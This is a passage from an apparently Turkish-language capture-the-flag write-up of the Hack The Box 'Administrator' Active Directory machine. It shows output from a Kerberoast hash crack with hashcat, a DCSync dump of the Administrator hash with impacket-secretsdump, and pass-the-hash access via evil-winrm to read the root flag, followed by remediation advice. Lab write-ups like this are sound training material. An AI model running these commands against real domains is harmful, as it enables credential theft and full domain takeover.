ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 513 MB (1483 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

$krb5tgs$23$*ethan$ADMINISTRATOR.HTB$administrator.htb/ethan*$9e13e113038bdd50591e8779253e845e$9410d907c4bbf5a0ea59e152cce4a7d1e6169f8797094bf5ff591e43d94baecc536006cab3b0e93639845ca944f65f43745f454ccaa256464fba3e8eb90586627b8c8fd04dd8b50eefc9072d39c32cfbb0613f7f6db577895580ae49de8b9dfe039e8b97a283931cae91f8c5a82d1bad7da809b10bf58438e281747edcf913f62590aff5691db2a7300df937b7d747f3541fe6a097a83307ac1cb9232e516ce742eeeda8890615f14099496cc29e340004fd1a0d662777fa3cf595466af7d9ff6b2b501cb5fbc97cd06303f7259fb48306de8b400abba5176e3f07faaea0827636ceaffe78d16a71fc46f90294498a4915d9db6216be8309b3890540160e09e5a407a7362967645ef4e43b7ff875ed5b93455411d69d621d829cb254acd35a9aae3f05e19bdde741b923567dda699e6b84fabbd41e24ebdf785f1c4e5b56a4c61175d6580a898c2b7f42490eb51caaad774ee67c9e876451eb4256a6ac2b74db24b8de236bf2c9cdfd66f8e378d93333c9851ea0900099e30f2f1eaaeb97ca86b03d3cd72ea8a29d658cffddc90d5da00b2a7bfe339ad0577fcf6d006241237bf753ee35db43c18c4e36166c7ab72234c4404a6fe0f9336da201c80ed6d5beb89b6c3584893f8abe0ed0354f47bc092224638cfd8fb26ad5069ea95f8ea0526d88f7fd8ffeb337dbfd6ace4e5c7e6b5551a1480cf7f4ad3f9ec2ebd12b14f7424009a278730986649fcf04084be0cb9c32fa4a12770c23c9d806c6f851ca6877059c9a859a9c96ea8bd52ad1d96fcf75c1eb77526576f69ce43f89349dca861d4c32b60eb18e10bc7f8714d7146edfc61783eeb60a6be5a48ba42d58c320262272fab7669a1a4c8cae511c489a4e6c814246af169ac4c662c8039de250ec3f62d0fbd9f52a10178fefa290b0f60f657a958f8ffe12f61deb020555dfa51236b6f8c0d656dcc1554e23d6674449ebd3da5acea3d37e0809ce3993da6d59a07c5a8cb0a062ff88a433bd0fd299bdf8de1ad74398c66ac6fbac7dfe1649a4346376d18eaabbd11a83ec1a495ea7527ef91b794bc5c19a604e963a1173544fa000ffb5cb836cbd54484232ea89000c5bb5b437982d13dbe37542661fc1dcfdc59436afdf89cca93ccd7eac9081827e792527ff91e2fff1566a7078941a8de5dc48df6d21c8e30f99195c7c5308d53f40c3f92a96fe5f38a4c68c7bc6d7dc24a784b409b9cf0be732eb16bb2849f7f26c715561214a6d81b9b62a4250c27806864b0f0d2200d097fa85eca9a2e5df8ffaefeb5b6720a94beb570520688d5d10b2f1136c315ee209c6e7daef413a7a6c53b471e4d717142b4a2b01913dce0d3cc2b5a3a713b018fdec4d4d011191339b85c302b106c694a763f877c41fb2da216dfcbdfce352c3442366c2c813388c69f8725f1ca19c6aeae29302ef6d09ca95d196411d0f09087158fe3cf4abd64a67fe4b17f954bb0e94dec14faf25d31d60945f2c39aa25acaea5b753f460386aee1957ebc88f09f57d949862d8ee7b3f406878:limpbizkit

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: $krb5tgs$23$*ethan$ADMINISTRATOR.HTB$administrator....406878
Time.Started.....: Thu Dec 10 08:25:16 2026 (0 secs)
Time.Estimated...: Thu Dec 10 08:25:16 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:   561.9 kH/s (2.34ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 8192/14344385 (0.06%)
Rejected.........: 0/8192 (0.00%)
Restore.Point....: 4096/14344385 (0.03%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: newzealand -> whitetiger
Hardware.Mon.#01.: Util: 45%

Started: Thu Dec 10 08:25:15 2026
Stopped: Thu Dec 10 08:25:18 2026
```

**Kırılan kimlik bilgisi:** `ethan : limpbizkit`

---

### 4.8 Bulgu #7 — Ethan'ın DCSync Yetkisiyle Administrator NT Hash'inin Çekilmesi

BloodHound'un gösterdiği gibi `ethan`, domain üzerinde **GetChangesInFilteredSet** (DCSync'in bir parçası) yetkisine sahip. Bu yetki, bir Domain Controller'ın bir diğerinden parola hash'lerini senkronize ederken kullandığı **Directory Replication Service (DRS)** protokolünü taklit ederek, normalde yalnızca Domain Controller'ların yapabileceği bir işlemi (kullanıcı hash'lerini çekmeyi) meşru bir domain kullanıcısı olarak yapmamızı sağlıyor.

```bash
impacket-secretsdump administrator.htb/ethan:'limpbizkit'@10.129.146.183 -just-dc-user Administrator
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:3dc553ce4b9fd20bd016e098d2d2fd2e:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:9d453509ca9b7bec02ea8c2161d2d340fd94bf30cc7e52cb94853a04e9e69664
Administrator:aes128-cts-hmac-sha1-96:08b0633a8dd5f1d6cbea29014caea5a2
Administrator:des-cbc-md5:403286f7cdf18385
[*] Cleaning up... 
```

**Etki:** `-just-dc-user Administrator` parametresiyle tüm domaini dökmek yerine doğrudan hedef hesabı belirttik; **Administrator**'ın NT hash'i (`3dc553ce4b9fd20bd016e098d2d2fd2e`) ve Kerberos AES anahtarları tek seferde elde edildi. Bu, DCSync yetkisinin ne kadar kritik olduğunu gösteriyor — tek bir kullanıcı hesabı üzerindeki bu hak, pratikte **tüm domainin anahtarını** teslim ediyor.

---

### 4.9 Root Flag — Pass-the-Hash ile Administrator Erişimi

```bash
evil-winrm -i 10.129.146.183 -u 'Administrator' -H '3dc553ce4b9fd20bd016e098d2d2fd2e'
```
```text
Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ../Desktop 
*Evil-WinRM* PS C:\Users\Administrator\Desktop> ls


    Directory: C:\Users\Administrator\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-ar---        12/10/2026  11:51 AM             34 root.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat root.txt
30d92d978d64c7e93661eba59b885583
```

**Root Flag:** `30d92d978d64c7e93661eba59b885583`

---

## 5. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | `Olivia → Michael` GenericAll | Michael'ın parolasının sıfırlanması |
| 2 | `Michael → Benjamin` ForceChangePassword | Benjamin'in ele geçirilmesi |
| 3 | Benjamin'in FTP erişimi + açık Password Safe dosyası | `alexander`, `emily`, `emma` kimlik bilgilerinin sızdırılması |
| 4 | Password Safe parolalarının domain kimlik bilgileriyle örtüşmesi | Credential reuse — `emily` WinRM erişimi (User Flag) |
| 5 | `Emily → Ethan` GenericWrite | Targeted Kerberoasting ile Ethan'ın parolasının kırılması |
| 6 | `Ethan` → Domain (GetChangesInFilteredSet / DCSync) | Administrator NT hash'inin doğrudan çekilmesi (Root Flag) |

**Genel Sonuç:** Zincirin tamamı, **aşırı geniş ACL devirleri (GenericAll, ForceChangePassword, GenericWrite), kurumsal dosya paylaşımında bulunan şifrelenmiş ama kırılabilir bir parola veritabanı, parola tekrar kullanımı ve bir servis hesabına tanınmış DCSync yetkisinin** birleşiminden oluşuyor; hiçbir bellek bozulması tabanlı exploit kullanılmadı.

---

## 6. Remediation / Mitigation Önerileri

1. **ACL Zincirinin Kırılması:** `Olivia → Michael → Benjamin` gibi birbirini tetikleyen `GenericAll`/`ForceChangePassword` zincirleri BloodHound ile düzenli taranmalı; bu haklar yalnızca gerekli Tier seviyesindeki yöneticilere verilmeli.
2. **FTP Servisinin Kaldırılması/Sıkılaştırılması:** Windows ortamında şifresiz FTP servisi, modern alternatifler (SFTP, HTTPS tabanlı dosya paylaşımı) varken kullanılmamalı; FTP zorunluysa erişim en az ayrıcalıklı gruplarla sınırlanmalı ve iletişim şifrelenmelidir (FTPS).
3. **Parola Yöneticisi Dosyalarının Paylaşımlardan Uzak Tutulması:** `.psafe3`, `.kdbx` gibi parola veritabanı dosyaları hiçbir koşulda SMB/FTP gibi erişilebilir paylaşımlarda saklanmamalı; bu dosyalar ele geçirildiğinde güçlü bir ana parola bile kaba kuvvetle kırılabilir.
4. **Parola Tekrar Kullanımının Önlenmesi:** Kullanıcıların kişisel parola yöneticilerindeki parolaları domain hesaplarında da kullanması (credential reuse), merkezi bir parola politikası ve kullanıcı farkındalık eğitimiyle engellenmeli; mümkünse MFA zorunlu kılınmalı.
5. **DCSync Yetkisinin Kısıtlanması:** `GetChanges`/`GetChangesAll`/`GetChangesInFilteredSet` hakları yalnızca Domain Controller bilgisayar hesapları ve sınırlı sayıdaki Tier-0 yönetici hesabına ait olmalı; `ethan` gibi sıradan bir kullanıcı hesabına bu hakkın verilmiş olması kritik bir yanlış yapılandırmadır ve acilen kaldırılmalıdır.
6. **Targeted Kerberoasting Savunması:** `servicePrincipalName` özniteliğine yazma izni veren `GenericWrite`/`GenericAll` gibi haklar sıradan kullanıcı hesaplarında bulunmamalı; ayrıca tüm hesap parolaları, kerberoasting saldırılarına karşı dayanıklı, uzun ve karmaşık olmalı (rockyou.txt gibi sözlüklerle kırılamayacak düzeyde).
7. **Kerberos Saat Senkronizasyonu:** Domain Controller ve tüm istemcilerin NTP senkronizasyonu düzenli izlenmeli; sürekli saat kayması hataları, hem operasyonel sorun hem de olası saldırı tespiti açısından bir uyarı sinyali olarak değerlendirilmeli.

---

## 7. Appendix

### A. Kullanılan Araçlar
`nmap`, `nxc (NetExec)`, `bloodhound-python` + BloodHound GUI, `bloodyAD`, `ftp`, `pwsafe2john`, `john (John the Ripper)`, `evil-winrm`, `impacket-GetUserSPNs`, `hashcat`, `ntpdate`/`faketime`/`timedatectl`, `impacket-secretsdump`

### B. ACL / Yetki Zinciri Özeti

| Kaynak | Yetki | Hedef |
|---|---|---|
| Olivia | GenericAll | Michael |
| Michael | ForceChangePassword | Benjamin |
| Benjamin | (FTP + Share Moderators) | Backup.psafe3 |
| emily (credential reuse) | — | WinRM erişimi |
| Emily | GenericWrite | Ethan |
| Ethan | GetChangesInFilteredSet (DCSync) | Domain (Administrator) |

### C. Flags

**User Flag:** `068e08cad3f685788330ad8673fd9078`
**Root Flag:** `30d92d978d64c7e93661eba59b885583`
